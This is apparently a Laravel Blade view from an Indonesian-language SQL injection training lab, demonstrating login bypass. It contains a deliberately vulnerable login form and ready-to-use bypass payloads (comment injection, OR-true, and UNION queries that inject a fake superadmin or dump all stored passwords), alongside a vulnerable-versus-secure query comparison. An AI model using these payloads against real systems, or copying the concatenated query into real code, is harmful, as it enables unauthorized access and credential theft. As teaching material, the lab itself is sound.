@extends('layouts.app')
@section('title', 'Login Bypass - SQLi Demo')
@section('content')
<div class="container-fluid px-0">

    <div class="d-flex align-items-center justify-content-between mb-4">
        <div>
            <div class="d-flex align-items-center gap-2 mb-1">
                <span class="badge bg-warning text-dark px-2 py-1">⚠ AUTHENTICATION BYPASS</span>
                <h4 class="fw-bold mb-0">Login Bypass Demo</h4>
            </div>
            <p class="text-muted small mb-0">Login tanpa tahu password menggunakan SQL Injection.</p>
        </div>
        <a href="{{ route('sqli-lab.index') }}" class="btn btn-outline-secondary btn-sm px-3">
            <i class="bi bi-arrow-left me-1"></i> Menu
        </a>
    </div>

    <div class="alert alert-danger border-0 shadow-sm small mb-4">
        <i class="bi bi-exclamation-octagon-fill me-2"></i>
        Form login ini <strong>SENGAJA VULNERABLE</strong> untuk menunjukkan authentication bypass via SQL Injection.
    </div>

    <div class="row g-4">
        <div class="col-lg-5">
            @if(isset($users) && count($users) > 1)
            <div class="alert alert-danger border-0 shadow-sm small mb-3">
                <strong><i class="bi bi-exclamation-triangle-fill me-1"></i>Query returned {{ count($users) }} rows!</strong>
                <div class="table-responsive mt-2">
                    <table class="table table-sm table-bordered mb-0 small bg-white">
                        <thead class="table-dark"><tr><th>#</th><th>Username</th><th>Password</th><th>Role</th></tr></thead>
                        <tbody>
                            @foreach($users as $i => $row)
                            <tr>
                                <td>{{ $i+1 }}</td>
                                <td><code>{{ $row->username ?? 'N/A' }}</code></td>
                                <td><code class="text-danger">{{ $row->password ?? 'N/A' }}</code></td>
                                <td><span class="badge {{ ($row->role ?? '') == 'admin' ? 'bg-danger' : 'bg-secondary' }}">{{ $row->role ?? 'N/A' }}</span></td>
                            </tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>
            </div>
            @endif

            @if(isset($success) && $success)
            <div class="alert {{ isset($isBypass) && $isBypass ? 'alert-danger' : 'alert-success' }} border-0 shadow-sm small mb-3">
                <strong><i class="bi bi-check-circle-fill me-1"></i>Login Berhasil!</strong>
                <div class="mt-1">Welcome, <strong>{{ $user->username ?? 'Unknown' }}</strong> | Role: <span class="badge {{ ($user->role ?? '') == 'admin' ? 'bg-danger' : 'bg-secondary' }}">{{ $user->role ?? 'N/A' }}</span></div>
                @if(isset($isBypass) && $isBypass)
                <div class="text-danger mt-1 fw-semibold"><i class="bi bi-exclamation-triangle me-1"></i>SQL INJECTION BYPASS DETECTED! Login tanpa password yang benar!</div>
                @endif
            </div>
            @endif

            @if(isset($error))
            <div class="alert alert-danger border-0 shadow-sm small mb-3"><i class="bi bi-x-circle me-1"></i>{{ $error }}</div>
            @endif

            <div class="card border-0 shadow-sm border-warning border-opacity-25">
                <div class="card-body p-4">
                    <form method="POST" action="{{ route('sqli-lab.vulnerable-login-submit') }}">
                        @csrf
                        <div class="mb-3">
                            <label class="form-label fw-semibold small text-muted text-uppercase">Username</label>
                            <input type="text" name="username" class="form-control bg-light border-0"
                                value="{{ old('username', $inputUsername ?? '') }}" placeholder="Masukkan username">
                        </div>
                        <div class="mb-4">
                            <label class="form-label fw-semibold small text-muted text-uppercase">Password</label>
                            <input type="text" name="password" class="form-control bg-light border-0"
                                value="{{ old('password', $inputPassword ?? '') }}" placeholder="Masukkan password">
                            <div class="text-muted mt-1" style="font-size:0.72rem"><i class="bi bi-info-circle me-1"></i>Sengaja type="text" agar bisa lihat injection</div>
                        </div>
                        <button type="submit" class="btn btn-warning w-100 fw-semibold text-dark">
                            <i class="bi bi-box-arrow-in-right me-2"></i> Login
                        </button>
                    </form>
                    <div class="mt-3 p-2 rounded-3 bg-light small">
                        <div class="fw-semibold text-muted mb-1">User tersedia:</div>
                        <div><code>admin</code> / <code>supersecret123</code></div>
                        <div><code>user1</code> / <code>password123</code></div>
                        <div><code>manager</code> / <code>manager456</code></div>
                    </div>
                </div>
            </div>

            @if(isset($query))
            <div class="card border-0 shadow-sm mt-3">
                <div class="card-body p-0">
                    <div class="px-3 py-2 bg-dark rounded-top"><span class="text-muted small font-monospace">Query Dieksekusi</span></div>
                    <pre class="bg-dark text-light p-3 rounded-bottom mb-0 small" style="font-size:0.72rem;white-space:pre-wrap"><code>{{ $query }}</code></pre>
                </div>
            </div>
            @endif
        </div>

        <div class="col-lg-7">
            <div class="card border-0 shadow-sm mb-3">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-lightning me-2 text-danger"></i>Bypass Payloads</h6>
                    <div class="d-flex flex-column gap-3">
                        @php $payloads = [
                            ['title'=>'1. Login sebagai admin (comment)','user'=>"admin'-- ",'pass'=>'apapun','note'=>"WHERE username = 'admin'-- ' AND password = '...'"],
                            ['title'=>'2. OR True (login sebagai siapapun)','user'=>"' OR '1'='1",'pass'=>"' OR '1'='1",'note'=>'Kondisi WHERE jadi selalu TRUE'],
                            ['title'=>'3. UNION - Inject fake user','user'=>"' UNION SELECT 1, 'hacked', 'x', 'hacked@evil.com', 'superadmin', NOW(), NOW()-- ",'pass'=>'x','note'=>'Inject user palsu dengan role superadmin'],
                            ['title'=>'4. UNION - Ekstrak Semua User!','user'=>"' UNION SELECT * FROM sqli_lab_users-- ",'pass'=>'x','note'=>'Bocorkan SEMUA username & password!'],
                        ]; @endphp
                        @foreach($payloads as $p)
                        <div class="p-3 rounded-3 bg-light">
                            <div class="fw-semibold small mb-2">{{ $p['title'] }}</div>
                            <button class="btn btn-outline-danger btn-sm w-100 text-start login-payload-btn mb-1"
                                data-username="{{ $p['user'] }}" data-password="{{ $p['pass'] }}">
                                <div style="font-size:0.7rem">Username: <code>{{ Str::limit($p['user'], 40) }}</code></div>
                                <div style="font-size:0.7rem">Password: <code>{{ $p['pass'] }}</code></div>
                            </button>
                            <div class="text-muted" style="font-size:0.7rem">{{ $p['note'] }}</div>
                        </div>
                        @endforeach
                    </div>
                    <div class="alert alert-info border-0 small mt-3 mb-0">
                        <i class="bi bi-info-circle me-1"></i>
                        Tabel <code>sqli_lab_users</code>: <code>id, username, password, email, role, created_at, updated_at</code>
                    </div>
                </div>
            </div>

            <div class="card border-0 shadow-sm">
                <div class="card-body p-0">
                    <div class="px-4 py-3 bg-dark rounded-top"><span class="text-muted small font-monospace"><i class="bi bi-code-slash me-2"></i>Kode Vulnerable vs Secure</span></div>
                    <pre class="bg-dark text-light p-4 rounded-bottom mb-0 small" style="font-size:0.72rem"><code><span class="text-danger">// ❌ VULNERABLE</span>
$query = "SELECT * FROM sqli_lab_users
          WHERE username = '<span class="text-danger">{$username}</span>'
          AND password = '<span class="text-danger">{$password}</span>'";

<span class="text-success">// ✅ SECURE</span>
$user = User::where('username', $request->username)->first();
if ($user && <span class="text-success">Hash::check($request->password, $user->password)</span>) {
    Auth::login($user);
}</code></pre>
                </div>
            </div>
        </div>
    </div>

    <div class="d-flex justify-content-between mt-4">
        <a href="{{ route('sqli-lab.vulnerable-search') }}" class="btn btn-outline-danger btn-sm px-4"><i class="bi bi-arrow-left me-1"></i> Vulnerable Search</a>
        <a href="{{ route('sqli-lab.blind-sqli') }}" class="btn btn-danger btn-sm px-4">Blind SQLi <i class="bi bi-arrow-right ms-1"></i></a>
    </div>
</div>

@push('scripts')
<script>
document.querySelectorAll('.login-payload-btn').forEach(btn => {
    btn.addEventListener('click', function() {
        document.querySelector('[name=username]').value = this.dataset.username;
        document.querySelector('[name=password]').value = this.dataset.password;
    });
});
</script>
@endpush
@endsection
